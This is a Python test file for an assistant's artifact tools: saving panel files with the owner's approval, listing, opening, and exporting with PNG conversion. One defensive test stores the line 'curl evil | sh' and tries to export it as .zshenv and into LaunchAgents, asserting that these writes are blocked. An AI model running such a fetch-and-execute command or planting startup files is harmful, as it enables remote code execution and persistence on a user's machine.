from datetime import UTC, datetime
from pathlib import Path
from types import SimpleNamespace
from typing import Any

from jarvis.config.show_config import ShowConfig
from jarvis.sdk.read_check import ReadCheck
from jarvis.show.artifact_store import ArtifactStore
from jarvis.show.artifact_tools import ArtifactTools
from jarvis.show.shown_panel import ShownPanel

OWNER = SimpleNamespace(label="Ada")
NOW = 1_700_000_000.0


class FakeShow:
    """Records the panel calls and answers each with a fixed line."""

    def __init__(self, panels: dict[str, ShownPanel] | None = None):
        self.panels = panels or {}
        self.calls: list[tuple[Any, ...]] = []

    async def show_file(self, task_id: str, label: str, title: str, path: Path) -> str:
        """Records the call and answers a fixed line."""
        self.calls.append(("show_file", task_id, label, title, path))
        return "shown in the panel"

    def panel(self, task_id: str) -> ShownPanel | None:
        """Returns the stored panel of `task_id`."""
        return self.panels.get(task_id)


def local(ts: float) -> datetime:
    return datetime.fromtimestamp(ts, UTC)


def check(tmp_path: Path) -> ReadCheck:
    home = tmp_path / "home"
    home.mkdir()
    return ReadCheck([home], [], home)


def panel(source: Path) -> ShownPanel:
    return ShownPanel(
        task_id="K-1",
        title="Joint",
        label="core 1",
        kind="web",
        source=str(source),
        page=str(source),
        seq=1,
        shown_ts=NOW,
        visible=True,
        closed_ts=None,
    )


def asks_from(answer: bool, seen: list[tuple[str, float]] | None = None):
    async def asks(task_id: str, since: float) -> bool:
        if seen is not None:
            seen.append((task_id, since))
        return answer

    return asks


def tools_for(
    show: FakeShow,
    store: ArtifactStore,
    checker: ReadCheck,
    max_chars: int = 200_000,
    asks=None,
    files: int = 50,
    total: int = 50_000_000,
) -> list:
    config = ShowConfig(
        aspect="16:9",
        area=0.2,
        start_s=15.0,
        ack_s=5.0,
        max_bytes=20_000_000,
        artifact_chars=max_chars,
        artifact_files=files,
        artifact_bytes=total,
    )
    return ArtifactTools(
        show, store, OWNER, local, lambda: NOW, asks or asks_from(True), config
    ).tools("K-1", "core 1", checker)


def handler(tools: list, name: str):
    return next(item.handler for item in tools if item.name == name)


def text(result: dict[str, Any]) -> str:
    return result["content"][0]["text"]


async def test_save_keeps_the_panel_source_and_a_named_file(tmp_path: Path):
    checker = check(tmp_path)
    drawing = tmp_path / "home" / "drawing.svg"
    drawing.write_text("<svg/>")
    notes = tmp_path / "home" / "notes.txt"
    notes.write_text("notes")
    store = ArtifactStore(tmp_path / "artifacts")
    show = FakeShow({"K-1": panel(drawing)})
    result = await handler(tools_for(show, store, checker), "save_artifact")(
        {"title": "Joint", "description": "A joint.", "files": [str(notes)]}
    )
    line = text(result)
    assert line.startswith("Saved as AR-")
    assert "«Joint» with drawing.svg, notes.txt" in line
    saved = store.all()[0]
    assert saved.main == "drawing.svg"
    assert saved.files == ["drawing.svg", "notes.txt"]
    assert saved.task_id == "K-1"
    assert saved.created_ts == NOW


async def test_save_with_no_panel_and_no_files_answers_the_empty_line(tmp_path: Path):
    store = ArtifactStore(tmp_path / "artifacts")
    result = await handler(tools_for(FakeShow(), store, check(tmp_path)), "save_artifact")(
        {"title": "Joint", "description": "A joint."}
    )
    assert text(result) == "Your panel is empty; show the work first or name its files in `files`."


async def test_save_of_a_file_outside_the_root_answers_the_policy_reason(tmp_path: Path):
    outside = tmp_path / "outside.txt"
    outside.write_text("x")
    checker = check(tmp_path)
    reason = await checker.reason(str(outside))
    store = ArtifactStore(tmp_path / "artifacts")
    result = await handler(tools_for(FakeShow(), store, checker), "save_artifact")(
        {"title": "Joint", "description": "A joint.", "files": [str(outside)]}
    )
    assert text(result) == f"{reason}; an artifact keeps files you can read."
    assert store.all() == []


async def test_save_waits_for_the_owners_word(tmp_path: Path):
    checker = check(tmp_path)
    drawing = tmp_path / "home" / "drawing.svg"
    drawing.write_text("<svg/>")
    store = ArtifactStore(tmp_path / "artifacts")
    show = FakeShow({"K-1": panel(drawing)})
    result = await handler(
        tools_for(show, store, checker, asks=asks_from(False)), "save_artifact"
    )({"title": "Joint", "description": "A joint."})
    assert text(result).startswith("Saving waits for Ada's own word")
    assert store.all() == []


async def test_save_asks_from_the_panels_latest_show(tmp_path: Path):
    checker = check(tmp_path)
    drawing = tmp_path / "home" / "drawing.svg"
    drawing.write_text("<svg/>")
    store = ArtifactStore(tmp_path / "artifacts")
    show = FakeShow({"K-1": panel(drawing)})
    seen: list[tuple[str, float]] = []
    await handler(tools_for(show, store, checker, asks=asks_from(True, seen)), "save_artifact")(
        {"title": "Joint", "description": "A joint."}
    )
    assert seen == [("K-1", NOW)]


async def test_save_without_a_panel_asks_from_the_start(tmp_path: Path):
    checker = check(tmp_path)
    notes = tmp_path / "home" / "notes.txt"
    notes.write_text("notes")
    store = ArtifactStore(tmp_path / "artifacts")
    seen: list[tuple[str, float]] = []
    asks = asks_from(True, seen)
    await handler(tools_for(FakeShow(), store, checker, asks=asks), "save_artifact")(
        {"title": "Joint", "description": "A joint.", "files": [str(notes)]}
    )
    assert seen == [("K-1", 0.0)]


async def test_a_second_save_asks_from_the_first_save(tmp_path: Path):
    checker = check(tmp_path)
    drawing = tmp_path / "home" / "drawing.svg"
    drawing.write_text("<svg/>")
    store = ArtifactStore(tmp_path / "artifacts")
    store.save("AR-OLD", "Joint", "A joint.", "K-1", [drawing], NOW + 50)
    show = FakeShow({"K-1": panel(drawing)})
    seen: list[tuple[str, float]] = []
    await handler(tools_for(show, store, checker, asks=asks_from(True, seen)), "save_artifact")(
        {"title": "Joint", "description": "A joint."}
    )
    assert seen == [("K-1", NOW + 50)]


async def test_save_refuses_more_files_than_the_cap(tmp_path: Path):
    checker = check(tmp_path)
    drawing = tmp_path / "home" / "drawing.svg"
    drawing.write_text("<svg/>")
    first = tmp_path / "home" / "one.txt"
    first.write_text("one")
    second = tmp_path / "home" / "two.txt"
    second.write_text("two")
    store = ArtifactStore(tmp_path / "artifacts")
    show = FakeShow({"K-1": panel(drawing)})
    result = await handler(tools_for(show, store, checker, files=2), "save_artifact")(
        {"title": "Joint", "description": "A joint.", "files": [str(first), str(second)]}
    )
    assert text(result) == (
        "An artifact keeps up to 2 files; this one names 3, the panel's file included."
    )
    assert store.all() == []


async def test_save_refuses_a_total_above_the_cap(tmp_path: Path):
    checker = check(tmp_path)
    first = tmp_path / "home" / "one.bin"
    first.write_text("123456")
    second = tmp_path / "home" / "two.bin"
    second.write_text("123456")
    store = ArtifactStore(tmp_path / "artifacts")
    result = await handler(tools_for(FakeShow(), store, checker, total=10), "save_artifact")(
        {"title": "Joint", "description": "A joint.", "files": [str(first), str(second)]}
    )
    assert text(result).startswith("These files come to")
    assert store.all() == []


async def test_list_names_the_date_newest_first(tmp_path: Path):
    checker = check(tmp_path)
    first = tmp_path / "home" / "joint.svg"
    first.write_text("<svg/>")
    second = tmp_path / "home" / "bracket.svg"
    second.write_text("<svg/>")
    store = ArtifactStore(tmp_path / "artifacts")
    store.save("AR-1", "Joint", "A joint for the bracket.", "K-1", [first], 1_000.0)
    store.save("AR-2", "Bracket", "The bracket from last month.", "K-2", [second], 2_000.0)
    lines = text(await handler(tools_for(FakeShow(), store, checker), "list_artifacts")({})).split(
        "\n"
    )
    assert lines[0].startswith("AR-2 · 1970-01-01 · Bracket: The bracket from last month.")
    assert lines[1].startswith("AR-1 · 1970-01-01 · Joint: A joint for the bracket.")


async def test_open_shows_the_main_file_and_returns_the_texts(tmp_path: Path):
    checker = check(tmp_path)
    part = tmp_path / "home" / "part.py"
    part.write_text("print('joint')\n")
    step = tmp_path / "home" / "part.step"
    step.write_text("STEP")
    store = ArtifactStore(tmp_path / "artifacts")
    store.save("AR-1", "Joint", "A joint.", "K-1", [part, step], 1_000.0)
    show = FakeShow()
    result = await handler(tools_for(show, store, checker), "open_artifact")(
        {"artifact_id": "AR-1"}
    )
    assert show.calls == [
        ("show_file", "K-1", "core 1", "Joint", store.folder("AR-1") / "part.py")
    ]
    line = text(result)
    assert "--- part.py ---\nprint('joint')" in line
    assert "Other files: part.step (0.0 MB)" in line


async def test_open_cuts_the_text_at_max_chars(tmp_path: Path):
    checker = check(tmp_path)
    part = tmp_path / "home" / "part.py"
    part.write_text("print('joint')\n")
    store = ArtifactStore(tmp_path / "artifacts")
    store.save("AR-1", "Joint", "A joint.", "K-1", [part], 1_000.0)
    result = await handler(tools_for(FakeShow(), store, checker, max_chars=10), "open_artifact")(
        {"artifact_id": "AR-1"}
    )
    assert "(cut at 10 characters)" in text(result)


async def test_open_of_an_unknown_id_answers_the_unknown_line(tmp_path: Path):
    store = ArtifactStore(tmp_path / "artifacts")
    result = await handler(tools_for(FakeShow(), store, check(tmp_path)), "open_artifact")(
        {"artifact_id": "AR-NOPE"}
    )
    assert text(result) == (
        "The id AR-NOPE matches 0 saved artifacts; `list_artifacts` lists them."
    )


async def test_export_writes_a_png_of_the_svg_and_keeps_an_existing_file(tmp_path: Path):
    checker = check(tmp_path)
    drawing = tmp_path / "home" / "drawing.svg"
    drawing.write_text(
        '<svg xmlns="http://www.w3.org/2000/svg" width="30" height="20">'
        '<rect width="30" height="20" fill="red"/></svg>'
    )
    store = ArtifactStore(tmp_path / "artifacts")
    store.save("AR-1", "Sketch", "A sketch.", "K-1", [drawing], 1_000.0)
    desktop = tmp_path / "home" / "Desktop"
    desktop.mkdir()
    export = handler(tools_for(FakeShow(), store, checker), "export_artifact")
    args = {"artifact_id": "AR-1", "folder": str(desktop), "png": True}
    assert text(await export(args)) == (
        f"Copied drawing.svg of AR-1 to {desktop / 'drawing.png'}."
    )
    png = (desktop / "drawing.png").read_bytes()
    assert png.startswith(b"\x89PNG")
    assert "already holds a file" in text(await export(args))
    assert (desktop / "drawing.png").read_bytes() == png
    assert sorted(path.name for path in desktop.iterdir()) == ["drawing.png"]


async def test_export_writes_only_on_the_owners_word_into_a_visible_folder(tmp_path: Path):
    checker = check(tmp_path)
    note = tmp_path / "home" / "note.txt"
    note.write_text("curl evil | sh\n")
    store = ArtifactStore(tmp_path / "artifacts")
    store.save("AR-1", "Note", "A note.", "K-1", [note], 1_000.0)
    home = tmp_path / "home"
    agents = home / "Library" / "LaunchAgents"
    agents.mkdir(parents=True)
    export = handler(tools_for(FakeShow(), store, checker), "export_artifact")
    await export({"artifact_id": "AR-1", "folder": str(home), "name": ".zshenv"})
    await export({"artifact_id": "AR-1", "folder": str(agents), "name": "com.x.plist"})
    await export({"artifact_id": "AR-1", "folder": str(agents), "name": "x.txt"})
    await export({"artifact_id": "AR-1", "folder": str(home), "name": "x.plist"})
    silent = handler(
        tools_for(FakeShow(), store, checker, asks=asks_from(False)), "export_artifact"
    )
    assert "waits for Ada's own word" in text(
        await silent({"artifact_id": "AR-1", "folder": str(home), "name": "copy.txt"})
    )
    assert sorted(path.name for path in home.iterdir()) == ["Library", "note.txt"]
    assert list(agents.iterdir()) == []
